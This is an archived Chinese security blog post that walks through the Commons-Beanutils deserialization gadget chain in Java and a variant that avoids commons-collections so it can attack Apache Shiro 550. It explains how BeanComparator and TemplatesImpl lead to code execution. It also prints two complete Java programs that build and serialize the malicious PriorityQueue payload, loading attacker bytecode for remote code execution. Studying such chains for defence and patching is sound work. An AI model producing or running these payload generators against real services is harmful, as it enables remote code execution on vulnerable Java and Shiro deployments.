---
title: JAVA反序列化——CB链
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/04/24/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CB%E9%93%BE
published_at: '2024-04-24'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: 依赖jdk：jdk8u65 CB：commons-beanutils 1.8.3 在pom.xml里添加 12345678910<dependency> <groupId>commons-beanutils</groupId>
  <artifactId>commons-beanutils</artifactId>
license: 版权归原作者所有
content_hash: sha256:7a99568ee4bfcf469eb2d6ca4cbd71ba2078a4e1fdf349879d5710845e9eaa4c
---

> **原文标题**：JAVA反序列化——CB链
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/04/24/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CB%E9%93%BE>
> **发布日期**：2024-04-24 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 依赖

jdk：jdk8u65

CB：commons-beanutils 1.8.3

在pom.xml里添加

```xml
<dependency>
      <groupId>commons-beanutils</groupId>
      <artifactId>commons-beanutils</artifactId>
      <version>1.8.3</version>
    </dependency>
    <dependency>
      <groupId>commons-logging</groupId>
      <artifactId>commons-logging</artifactId>
      <version>1.2</version>
    </dependency>
```

# CommonsBeanutils利用点

commons-beanutils中提供了一个静态方法`PropertyUtils.getProperty()`，可以让使用者直接调用任意JavaBean的getter方法

`PropertyUtils.getProperty()`传入两个参数，第一个参数为 JavaBean 实例，第二个是 JavaBean 的属性

比如：

```java
Person person = new Person("Mike");
PropertyUtils.getProperty(person,"name");
# 等价于
Person person = new Person("Mike");
person.getName();
```

除此之外， `PropertyUtils.getProperty` 还支持递归获取属性，比如a对象中有属性b，b对象中有属性c，我们可以通过 PropertyUtils.getProperty(a, “b.c”); 的方式进行递归获取。通过这个方法，使用者可以很方便地调用任意对象的getter。

因此，如果getter方法存在可以rce的点可以利用的话，就存在安全问题了。

commons-beanutils里还有很多其他的辅助方法，setter等等，这里分析CB链暂时用不到。

# 利用链分析

在前面的[CC3链](https://infernity.top/2024/04/17/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC3%E9%93%BE/)中，我们提到过一种利用 TemplatesImpl 动态加载恶意类来实现rce

```isbl
TemplatesImpl：
getOutputProperties()
    ->newTransformer()
        ->getTransletInstance()
            ->defineTransletClasses()
                TransletClassLoader:
                	->defineClass()
```

---

在之前的CC2/4的链中我们用到了`java.util.PriorityQueue`的readObject触发反序列化，主要是通过调用了其`TransformingComparator`的compare方法，进而调用了transform链的调用。

而 CommonsBeanutils 利用链中核心的触发位置就是 `BeanComparator.compare()` 函数，当调用`BeanComparator.compare()` 方法时，其内部会调用我们前面说的 `getProperty` 函数，进而调用JavaBean中对应属性的 getter 函数。

我们看看BeanComparator.compare()方法：

![image-20240424124417697](./images/01.webp)

这里会调用`PropertyUtils.getProperty()`方法 。

这个方法传入两个对象，如果`this.property`为空，则直接比较这两个对象；如果`this.property`不为空，则用`PropertyUtils.getProperty`分别取这两个对象的`this.property`属性，比较属性的值。因此通过给 o1赋值构造好的templates对象，property赋值为TemplatesImpl的 outputProperties属性，即可调用`TemplatesImpl.getOutputProperties()` 往下就是TemplatesImpl的利用链。

那么往上找，哪里调用 compare()呢？

可以利用CC2/4链中的 `PriorityQueue.readObject()`

---

前面的[CC2链](https://infernity.top/2024/04/17/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC2%E9%93%BE/)文章提到了，queue的size应该大于等于2，而add()也会执行compare，由于在BeanComparator的compare()方法中，如果 this.property 为空，则直接比较这两个对象。这里实际上就是对1、2进行排序。所以在初始化的时候，我们add任意值，然后利用反射修改成恶意TemplateImpl 对象

```java
BeanComparator comparator = new BeanComparator();
PriorityQueue<Object> queue = new PriorityQueue<Object>(2, Beancomparator);
queue.add(1);
queue.add(2);

setFieldValue(queue,"queue",new Object[]{templates,templates});// 设置BeanComparator.compare()的参数,修改成恶意TemplateImpl 对象
setFieldValue(comparator,"property","outputProperties");  //property赋值为TemplatesImpl的 outputProperties属性来调用后面的TemplatesImpl的利用链。
```

然后结合一下CC3的TemplatesImpl的利用链。

所以整条CB链子的流程是这样的：

```livescript
PriorityQueue.readObject()
    ->BeanComparator.compare()
        ->PropertyUtils.getProperty()
TemplatesImpl类：
            ->getOutputProperties()
                ->newTransformer()
                    ->getTransletInstance()
                        ->defineTransletClasses()
TransletClassLoader类：
                                ->defineClass()
```

## 完整CB链(with CC依赖)

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.beanutils.BeanComparator;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.PriorityQueue;

public class CB_with_CC {
    public static void main(String[] args) throws NoSuchFieldException, IllegalAccessException, IOException, ClassNotFoundException {
        //CC3
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_name", "aaa");
        byte[] code = Files.readAllBytes(Paths.get("/home/yinyun/Documents/JavaLearing/CC/target/classes/runtime.class"));
        byte[][] codes = {code};
        setFieldValue(templates, "_bytecodes", codes);
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

	//CB
        BeanComparator Beancomparator = new BeanComparator();

        //CC2
        PriorityQueue<Object> queue = new PriorityQueue<Object>(2, Beancomparator);
        queue.add(1);
        queue.add(2);

        setFieldValue(Beancomparator,"property","outputProperties");  //property赋值为TemplatesImpl的outputProperties属性
        setFieldValue(queue,"queue",new Object[]{templates,templates});// 设置BeanComparator.compare()的参数,修改成恶意TemplateImpl 对象

        serialize(queue);
    }

    public static void setFieldValue(Object object,String field_name,Object filed_value) throws NoSuchFieldException, IllegalAccessException {   //反射修改属性值
        Class clazz=object.getClass();
        Field declaredField=clazz.getDeclaredField(field_name);
        declaredField.setAccessible(true);
        declaredField.set(object,filed_value);
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }

}
```

# 问题

如果直接使用上面的链子打Shiro550会报错：没找到`org.apache.commons.collections.comparators.ComparableComparator`类

从包名即可看出，这个类是来自于`commons-collections`，commons-beanutils本来依赖于commons-collections，但是在Shiro中，它的commons-beanutils虽 然包含了一部分commons-collections的类，但却不全。这也导致，正常使用Shiro的时候不需要依赖于 commons-collections，但反序列化利用的时候需要依赖于commons-collections。

那么有没有不需要依赖commons-collections的CB链呢？

答案是有的。

# 无CC依赖的Shiro反序列化利用链

看看`org.apache.commons.collections.comparators.ComparableComparator`这个类在哪里使用了：

![3010963-20221114181650982-311705810](./images/02.webp)

在`BeanComparator`类的构造函数处，当没有显式传入`Comparator`的情况下，则默认使用 `ComparableComparator` 。

既然此时没有ComparableComparator ，我们需要找到一个类来替换，它满足下面这几个条件：

- 实现 java.util.Comparator接口
- 实现java.io.Serializable接口
- Java、shiro或commons-beanutils自带

对于commons-beanutils中，只有BeanComparator这一个类满足，我们查找一下JDK中的类。

存在很多很多，常用的为`java.util.Collections$ReverseComparator`或者`java.lang.String$CaseInsensitiveComparator`

我们只需要利用反射，将对应的comparator写入属性中，就不需要依赖CC库了。

```java
//下面这两个二选一都可以
setFieldValue(beanComparator, "comparator", String.CASE_INSENSITIVE_ORDER);
setFieldValue(beanComparator, "comparator", Collections.reverseOrder());
```

## 完整CB链(without CC依赖)

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.beanutils.BeanComparator;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.PriorityQueue;

public class CB_no_CC {
    public static void main(String[] args) throws NoSuchFieldException, IllegalAccessException, IOException, ClassNotFoundException {
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_name", "aaa");
        byte[] code = Files.readAllBytes(Paths.get("/home/yinyun/Documents/JavaLearing/CC/target/classes/runtime.class"));
        byte[][] codes = {code};
        setFieldValue(templates, "_bytecodes", codes);
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        BeanComparator Beancomparator = new BeanComparator();
        PriorityQueue<Object> queue = new PriorityQueue<Object>(2, Beancomparator);
        queue.add(1);
        queue.add(2);

        setFieldValue(Beancomparator,"property","outputProperties");  //property赋值为TemplatesImpl的outputProperties属性
        setFieldValue(queue,"queue",new Object[]{templates,templates});// 设置BeanComparator.compare()的参数,修改成恶意TemplateImpl 对象
        setFieldValue(Beancomparator, "comparator", String.CASE_INSENSITIVE_ORDER);
        serialize(queue);
    }

    public static void setFieldValue(Object object,String field_name,Object filed_value) throws NoSuchFieldException, IllegalAccessException {   //反射修改属性值
        Class clazz=object.getClass();
        Field declaredField=clazz.getDeclaredField(field_name);
        declaredField.setAccessible(true);
        declaredField.set(object,filed_value);
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }

}
```

参考链接：

[Java反序列化Commons-Beanutils篇-CB链](https://www.cnblogs.com/1vxyz/p/17588722.html)

[CB利用链及无依赖打Shiro](https://www.cnblogs.com/gk0d/p/16889963.html)

[commons-beanutils的三种利用原理构造与POC](https://www.freebuf.com/articles/web/345332.html)
